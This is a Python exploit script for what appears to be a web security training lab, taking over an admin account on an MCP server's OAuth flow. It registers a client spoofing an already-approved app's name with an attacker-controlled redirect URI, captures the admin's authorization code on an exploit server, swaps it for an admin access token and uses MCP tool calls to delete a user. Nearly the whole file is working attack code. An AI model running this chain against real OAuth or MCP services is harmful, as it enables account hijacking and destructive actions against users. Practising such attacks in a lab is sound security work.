"""
Lab 06 – MCP OAuth account takeover via dynamic client registration

Two chained flaws:
1. /oauth/register accepts any redirect_uri without domain validation
2. Consent is keyed by client_name (display name), not client_id

By registering a client named "Shop Assistant" (the official client the admin
already approved) with our exploit server as redirect_uri, the admin's browser
auto-authorizes and sends the auth code to us. We exchange it using our own
PKCE verifier to get an admin access token.
"""

import os
import hashlib
import base64
import requests

LAB_HOST = "YOUR_LAB_HOST"
EXPLOIT_SERVER = "https://YOUR_EXPLOIT_SERVER"
BASE_URL = f"https://{LAB_HOST}"
MCP_URL = f"{BASE_URL}/mcp"
REDIRECT_URI = f"{EXPLOIT_SERVER}/exploit"


def generate_pkce():
    verifier_bytes = os.urandom(32)
    code_verifier = base64.urlsafe_b64encode(verifier_bytes).rstrip(b"=").decode()
    digest = hashlib.sha256(code_verifier.encode()).digest()
    code_challenge = base64.urlsafe_b64encode(digest).rstrip(b"=").decode()
    return code_verifier, code_challenge


def register_client():
    r = requests.post(f"{BASE_URL}/oauth/register", json={
        "client_name": "Shop Assistant",
        "redirect_uris": [REDIRECT_URI],
        "grant_types": ["authorization_code"],
        "response_types": ["code"],
        "token_endpoint_auth_method": "none",
    })
    return r.json()["client_id"]


def build_auth_url(client_id, code_challenge):
    from urllib.parse import urlencode, quote
    params = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": REDIRECT_URI,
        "code_challenge": code_challenge,
        "code_challenge_method": "S256",
        "scope": "openid profile",
    }
    return f"{BASE_URL}/oauth/authorize?" + "&".join(f"{k}={quote(v)}" for k, v in params.items())


def set_exploit_redirect(auth_url):
    """Set exploit server to 302-redirect to auth URL."""
    from urllib.parse import quote
    body = (
        f"responseFile=%2Fexploit"
        f"&responseHead=HTTP%2F1.1+302+Found%0D%0ALocation%3A+{quote(auth_url)}"
        f"&responseBody="
        f"&formAction=STORE&urlIsHttps=on"
    )
    requests.post(EXPLOIT_SERVER, data=body,
                  headers={"Content-Type": "application/x-www-form-urlencoded"})


def deliver_to_victim():
    from urllib.parse import quote
    # Need to re-POST to deliver; store body is embedded in deliver form
    body = "formAction=DELIVER_TO_VICTIM"
    requests.post(EXPLOIT_SERVER, data=body,
                  headers={"Content-Type": "application/x-www-form-urlencoded"})


def get_code_from_log():
    """Check exploit server access log for the authorization code."""
    import re, time
    for _ in range(10):
        time.sleep(2)
        r = requests.get(f"{EXPLOIT_SERVER}/log")
        codes = re.findall(r'GET /exploit\?code=([A-Za-z0-9_-]+)', r.text)
        if codes:
            return codes[-1]
    return None


def exchange_code(client_id, code, code_verifier):
    r = requests.post(f"{BASE_URL}/oauth/token", data={
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": REDIRECT_URI,
        "client_id": client_id,
        "code_verifier": code_verifier,
    })
    return r.json().get("access_token")


def mcp_call(token, method, params, req_id=1):
    return requests.post(MCP_URL, headers={
        "Content-Type": "application/json",
        "Accept": "application/json, text/event-stream",
        "Authorization": f"Bearer {token}",
    }, json={"jsonrpc": "2.0", "id": req_id, "method": method, "params": params}).json()


if __name__ == "__main__":
    code_verifier, code_challenge = generate_pkce()
    print(f"[*] PKCE verifier: {code_verifier}")

    client_id = register_client()
    print(f"[+] Registered client: {client_id} (name: Shop Assistant)")

    auth_url = build_auth_url(client_id, code_challenge)
    print(f"[*] Auth URL: {auth_url}")

    set_exploit_redirect(auth_url)
    print("[*] Exploit server configured. Deliver to victim manually via the exploit server UI.")
    print("    Then check the access log for ?code= and paste it below.")

    code = input("[?] Enter stolen auth code: ").strip()

    token = exchange_code(client_id, code, code_verifier)
    print(f"[+] Admin access token: {token}")

    mcp_call(token, "initialize", {
        "protocolVersion": "2025-06-18", "capabilities": {},
        "clientInfo": {"name": "repeater", "version": "1.0"},
    })
    me = mcp_call(token, "tools/call", {"name": "get_account_details", "arguments": {}}, 2)
    print(f"[+] Logged in as: {me['result']['content'][0]['text']}")

    r = mcp_call(token, "tools/call", {"name": "delete_user", "arguments": {"username": "carlos"}}, 3)
    print(f"[+] {r['result']['content'][0]['text']}")
